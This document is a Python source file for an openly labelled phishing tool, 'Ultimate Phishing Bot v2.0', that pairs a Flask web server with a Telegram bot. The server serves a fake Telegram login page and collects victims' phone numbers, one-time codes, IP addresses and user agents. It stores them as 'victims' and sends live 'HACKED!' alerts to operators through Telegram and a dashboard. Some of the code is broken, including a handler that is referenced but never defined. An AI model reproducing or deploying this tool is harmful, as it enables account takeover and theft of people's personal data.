import os
import asyncio
import logging
import random
import json
import threading
from datetime import datetime, timedelta
from flask import Flask, request, jsonify, send_from_directory, render_template_string
from flask_socketio import SocketIO, emit
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes, CallbackQueryHandler
from cryptography.fernet import Fernet
import qrcode
from PIL import Image
from database import Database
from config import *

app = Flask(__name__)
app.config['a1b2c3d4e5f67890abcdef1234567890abcdef1234567890abcdef1234567890'] = 'your-super-secret-key'
socketio = SocketIO(app, cors_allowed_origins="*")
db = Database(DATABASE)

# Encryption
key = Fernet.generate_key()
cipher = Fernet(key)

logging.basicConfig(level=logging.INFO)
logger = logging.getLogger(__name__)

# Global storage
active_otps = {}
victim_sessions = {}

@app.route('/')
def index():
    with open('templates/telegram_login.html', 'r', encoding='utf-8') as f:
        return f.read()

@app.route('/api/contact', methods=['POST'])
def api_contact():
    data = request.json
    phone = data.get('phone', '').strip()
    
    if not phone.startswith('+'):
        phone = '+' + phone.lstrip('+')
    
    # Generate OTP
    otp = str(random.randint(100000, 999999))
    active_otps[phone] = {
        'otp': otp,
        'expires': datetime.now() + OTP_EXPIRY,
        'ip': request.remote_addr,
        'ua': request.headers.get('User-Agent', '')
    }
    
    # Save to DB
    victim_data = {
        'phone': phone,
        'otp': otp,
        'ip': request.remote_addr,
        'user_agent': request.headers.get('User-Agent', ''),
        'session': victim_sessions.get(phone, {})
    }
    victim_id = db.add_victim(victim_data)
    
    # Real-time notification
    socketio.emit('new_victim', {
        'id': victim_id,
        'phone': phone,
        'otp': otp,
        'timestamp': datetime.now().isoformat()
    })
    
    logger.info(f"🎯 New victim: {phone} | OTP: {otp}")
    asyncio.create_task(notify_telegram(f"🎯 NEW VICTIM\n📱 {phone}\n🔑 OTP: `{otp}`"))
    
    return jsonify({'success': True})

@app.route('/api/verify', methods=['POST'])
def api_verify():
    data = request.json
    phone = data.get('phone')
    otp_input = data.get('otp')
    
    if phone in active_otps and active_otps[phone]['otp'] == otp_input:
        # SUCCESS - Account HACKED
        db.mark_hacked(db.add_victim({
            'phone': phone,
            'otp': otp_input,
            'ip': request.remote_addr,
            'status': 'hacked'
        }))
        
        socketio.emit('victim_hacked', {'phone': phone})
        asyncio.create_task(notify_telegram(f"✅ HACKED!\n📱 {phone}\n🔓 Full Access Gained!"))
        
        del active_otps[phone]
        return jsonify({'success': True, 'message': 'Login successful'})
    
    return jsonify({'success': False, 'message': 'Invalid OTP'})

# Telegram Bot Handlers
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id not in ADMIN_IDS:
        await update.message.reply_text("❌ Access Denied!")
        return
    
    keyboard = [
        [InlineKeyboardButton("🌐 Phishing Page", url=f"{WEBHOOK_URL}/")],
        [InlineKeyboardButton("📊 Dashboard", callback_data="dashboard")],
        [InlineKeyboardButton("📱 QR Code", callback_data="qr")]
    ]
    await update.message.reply_text(
        f"🚀 **Ultimate Phishing Bot v2.0**\n\n"
        f"✅ Status: **Online**\n"
        f"📱 Victims: **{len(db.get_recent_victims())}**\n"
        f"🔒 Encrypted: **Yes**\n\n"
        f"Click buttons to start:",
        reply_markup=InlineKeyboardMarkup(keyboard),
        parse_mode='Markdown'
    )

async def dashboard_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    
    victims = db.get_recent_victims(15)
    if not victims:
        await query.edit_message_text("📭 No victims yet!")
        return
    
    msg = "📊 **RECENT VICTIMS:**\n\n"
    for v in victims:
        status = "✅" if v['status'] == 'hacked' else "⏳"
        msg += f"{status} `{v['phone']}` - {v['hacked_at'] or 'Pending'}\n"
    
    await query.edit_message_text(msg, parse_mode='Markdown')

async def handle_contact(update: Update, context: ContextTypes.DEFAULT_TYPE):
    contact = update.message.contact
    phone = contact.phone_number
    
    otp = str(random.randint(100000, 999999))
    active_otps[phone] = {'otp': otp, 'expires': datetime.now() + OTP_EXPIRY}
    
    await update.message.reply_text(
        f"✅ Contact captured!\n\n"
        f"📱 **{phone}**\n"
        f"🔑 **OTP: `{otp}`**\n\n"
        f"⏰ Expires in 5 min\n\n"
        f"[Verify Here]({WEBHOOK_URL}/)",
        parse_mode='Markdown',
        reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🔗 Open Page", url=f"{WEBHOOK_URL}/")]])
    )

# SocketIO Events
@socketio.on('connect')
def handle_connect():
    emit('status', {'message': 'Connected to dashboard'})

def notify_telegram(message):
    """Send to all admins"""
    loop = asyncio.new_event_loop()
    asyncio.set_event_loop(loop)
    loop.run_until_complete(send_to_admins(message))
    loop.close()

async def send_to_admins(message):
    application = Application.builder().token(BOT_TOKEN).build()
    for admin_id in ADMIN_IDS:
        try:
            await application.bot.send_message(admin_id, message, parse_mode='Markdown')
        except: pass

def run_flask():
    socketio.run(app, host='0.0.0.0', port=5000, debug=False)

def main():
    # Flask thread
    flask_thread = threading.Thread(target=run_flask, daemon=True)
    flask_thread.start()
    
    # Telegram Bot
    application = Application.builder().token(BOT_TOKEN).build()
    
    application.add_handler(CommandHandler("start", start))
    application.add_handler(CallbackQueryHandler(dashboard_callback, pattern="dashboard"))
    application.add_handler(MessageHandler(filters.CONTACT, handle_contact))
    application.add_handler(MessageHandler(filters.Regex("qr"), handle_qr))
    
    logger.info("🚀 Ultimate Bot Started!")
    logger.info(f"🌐 Web: http://localhost:5000")
    
    application.run_polling()

if __name__ == '__main__':
    main()
